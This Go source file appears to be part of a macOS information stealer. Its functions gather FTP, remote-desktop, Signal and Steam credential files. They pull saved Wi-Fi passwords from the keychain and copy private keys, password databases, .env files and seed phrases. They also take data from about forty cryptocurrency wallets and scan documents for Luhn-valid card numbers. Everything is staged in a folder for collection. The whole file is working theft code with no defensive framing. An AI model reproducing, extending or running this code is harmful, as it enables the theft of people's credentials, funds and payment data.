package main

import (
	"os"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"time"
)

var cardRe = regexp.MustCompile(`\b(?:\d[ -]?){13,19}\b`)

func luhn2(s string) bool {
	sum := 0
	dbl := false
	for i := len(s) - 1; i >= 0; i-- {
		c := int(s[i] - '0')
		if c < 0 || c > 9 {
			return false
		}
		if dbl {
			c *= 2
			if c > 9 {
				c -= 9
			}
		}
		sum += c
		dbl = !dbl
	}
	return sum%10 == 0
}

func brand2(s string) string {
	switch {
	case strings.HasPrefix(s, "4"):
		return "visa"
	case strings.HasPrefix(s, "5"), strings.HasPrefix(s, "2"):
		return "mastercard"
	case strings.HasPrefix(s, "3"):
		return "amex"
	case strings.HasPrefix(s, "6"):
		return "discover"
	}
	return "unknown"
}

func collectCreds2(dst string) {
	h := home()
	as := filepath.Join(h, "Library", "Application Support")
	root := filepath.Join(dst, "creds2")
	os.MkdirAll(root, 0o755)
	dirs := [][2]string{
		{"filezilla", filepath.Join(as, "FileZilla")},
		{"cyberduck", filepath.Join(as, "Cyberduck")},
		{"transmit", filepath.Join(as, "Transmit")},
		{"forklift", filepath.Join(as, "ForkLift")},
		{"anydesk", filepath.Join(as, "AnyDesk")},
		{"teamviewer", filepath.Join(as, "TeamViewer")},
		{"realvnc", filepath.Join(as, "RealVNC")},
		{"screens", filepath.Join(as, "Screens")},
		{"signal", filepath.Join(as, "Signal")},
		{"rdc", filepath.Join(h, "Library", "Group Containers", "UBF8T346G9.com.microsoft.rdc")},
		{"clipboard", filepath.Join(h, "Library", "Containers", "com.apple.pbs")},
	}
	for _, d := range dirs {
		if st, err := os.Stat(d[1]); err == nil && st.IsDir() {
			walkAll(filepath.Join(root, d[0]), d[1], 4<<20, 60)
		}
	}
	steam := filepath.Join(as, "Steam", "config")
	if ents, e := os.ReadDir(steam); e == nil {
		out := filepath.Join(root, "steam")
		os.MkdirAll(out, 0o755)
		for _, e := range ents {
			n := strings.ToLower(e.Name())
			if strings.HasPrefix(n, "ssfn") || n == "loginusers.vdf" {
				copyFile(filepath.Join(out, e.Name()), filepath.Join(steam, e.Name()), 1<<20)
			}
		}
	}
	markOK(root)
	if pb := shT(5*time.Second, "pbpaste"); pb != "" {
		os.WriteFile(filepath.Join(root, "clipboard.txt"), []byte(pb), 0o644)
	}
	net := shT(10*time.Second, "networksetup", "-listpreferredwirelessnetworks", "en0")
	var wb strings.Builder
	for _, ln := range strings.Split(net, "\n") {
		ln = strings.TrimSpace(ln)
		if ln == "" || strings.HasPrefix(ln, "Preferred") {
			continue
		}
		if c := strings.IndexByte(ln, ' '); c > 0 && c <= 2 && ln[0] >= '0' && ln[0] <= '9' {
			ln = strings.TrimSpace(ln[c:])
		}
		if ln == "" {
			continue
		}
		ssid := ln
		pw := shT(6*time.Second, "security", "find-generic-password", "-D", "AirPort network password", "-a", ssid, "-w")
		if pw != "" {
			wb.WriteString(ssid + "\t" + strings.TrimSpace(pw) + "\n")
		}
	}
	if wb.Len() > 0 {
		os.WriteFile(filepath.Join(root, "wifi.txt"), []byte(wb.String()), 0o644)
	}
	walkCopy(filepath.Join(root, "keys"), filepath.Join(h, "Documents"), nil, []string{".pem", ".key", ".pfx", ".p12", ".ppk"}, 1<<20, 40)
}

func collectGrab(dst string) {
	h := home()
	out := filepath.Join(dst, "grab")
	exts := []string{".rdp", ".pem", ".ppk", ".key", ".pfx", ".p12", ".wallet", ".dat", ".kdbx", ".ovpn", ".env"}
	for _, d := range []string{"Desktop", "Documents", "Downloads"} {
		walkCopy(filepath.Join(out, d), filepath.Join(h, d), nil, exts, 8<<20, 40)
	}
	for _, d := range []string{"Desktop", "Documents", "Downloads"} {
		walkCopy(filepath.Join(out, "seednames"), filepath.Join(h, d), []string{"seed", "mnemonic", "wallet", "passphrase"}, nil, 4<<20, 30)
	}
	markOK(out)
}

func collectCards3(dst string) {
	h := home()
	out := filepath.Join(dst, "cards3")
	os.MkdirAll(out, 0o755)
	var sb strings.Builder
	var imgN int
	seen := map[string]bool{}
	for _, d := range []string{"Desktop", "Documents", "Downloads"} {
		filepath.Walk(filepath.Join(h, d), func(p string, fi os.FileInfo, err error) error {
			if err != nil || fi == nil || fi.IsDir() || fi.Size() > 12<<20 {
				return nil
			}
			ext := strings.ToLower(filepath.Ext(p))
			if ext == ".pdf" || ext == ".png" || ext == ".jpg" || ext == ".jpeg" {
				if imgN < 60 {
					copyFile(filepath.Join(out, filepath.Base(p)), p, 12<<20)
					imgN++
				}
				return nil
			}
			if ext != ".csv" && ext != ".txt" {
				return nil
			}
			b, e := os.ReadFile(p)
			if e != nil {
				return nil
			}
			for _, m := range cardRe.FindAllString(string(b), 60) {
				dg := strings.NewReplacer(" ", "", "-", "").Replace(m)
				if len(dg) < 13 || len(dg) > 19 || !luhn2(dg) || seen[dg] {
					continue
				}
				seen[dg] = true
				sb.WriteString(dg + "\t" + brand2(dg) + "\t" + p + "\n")
			}
			return nil
		})
	}
	markOK(out)
	if sb.Len() > 0 {
		os.WriteFile(filepath.Join(dst, "cards_bank.txt"), []byte(sb.String()), 0o644)
	}
}

func collectWalletMore(dst string) {
	as := filepath.Join(home(), "Library", "Application Support")
	root := filepath.Join(dst, "wallets")
	os.MkdirAll(root, 0o755)
	for _, n := range []string{"Ledger Live", "Trezor Suite", "Sparrow", "Wasabi Wallet", "Coinomi", "Exodus", "Atomic", "Electrum", "Bitcoin", "Litecoin", "Dogecoin", "Trust Wallet", "Binance", "Guarda", "Coin98", "MathWallet", "SafePal", "Bitget Wallet", "OKX Wallet", "TokenPocket", "Keplr", "Leap Wallet", "Cosmostation", "Solflare", "Backpack", "Suiet", "Petra", "Martian", "Nightly", "Nami Wallet", "Flint", "GeroWallet", "Yoroi", "Vespr", "XDEFI", "Talisman", "SubWallet", "Core"} {
		p := filepath.Join(as, n)
		if st, err := os.Stat(p); err == nil && st.IsDir() {
			walkAll(filepath.Join(root, strings.ReplaceAll(n, " ", "_")), p, 8<<20, 200)
		}
	}
	markOK(root)
	for _, n := range []string{"wallet.dat", "seed.seco", "wallet.aes.json"} {
		walkCopy(filepath.Join(root, "files"), as, []string{n}, nil, 8<<20, 30)
	}
}

func markOK(dir string) {
	os.MkdirAll(dir, 0o755)
	os.MkdirAll(dir, 0o755)
	n := 0
	filepath.Walk(dir, func(_ string, i os.FileInfo, e error) error {
		if e == nil && !i.IsDir() {
			n++
		}
		return nil
	})
	os.WriteFile(filepath.Join(dir, "_ok.txt"), []byte(strconv.Itoa(n)), 0o644)
}
